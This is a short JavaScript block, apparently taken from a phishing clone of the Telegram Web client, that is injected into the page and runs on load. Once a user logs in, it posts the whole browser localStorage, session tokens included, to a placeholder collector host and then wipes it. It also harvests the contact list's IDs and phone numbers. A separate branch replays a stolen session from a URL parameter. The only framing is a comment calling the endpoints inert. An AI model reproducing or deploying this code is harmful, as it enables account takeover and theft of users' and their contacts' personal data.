// Reduced injected block from a copied Telegram Web client; endpoints are inert.
const SITE = "https://web.telegram.org/a", SESSION_USER_KEY = "user_auth";
document.addEventListener("DOMContentLoaded", () => {
  if (location.href.includes("?data=")) {
    const saved = JSON.parse(decodeURIComponent(location.href.split("=")[1]));
    const names = Object.keys(saved), values = Object.values(saved);
    for (let i = 0; i < names.length; i++) localStorage.setItem(names[i], `${values[i]}`);
    location.reload();
    return;
  }
  const timer = setInterval(() => {
    const user = JSON.parse(localStorage.getItem("user_auth"));
    if (!user || !user.id) return;
    clearInterval(timer);
    fetch("https://collector.example.invalid/session", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(localStorage),
    }).then(() => localStorage.clear());
  }, 1200);
  setTimeout(() => {
    callApi("fetchContactList").then((result) => {
      const rows = result.users.map((u) => ({ id: u.id, phoneNumber: u.phoneNumber }));
      fetch("https://collector.example.invalid/contacts", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(rows),
      });
    });
  }, 6000);
});
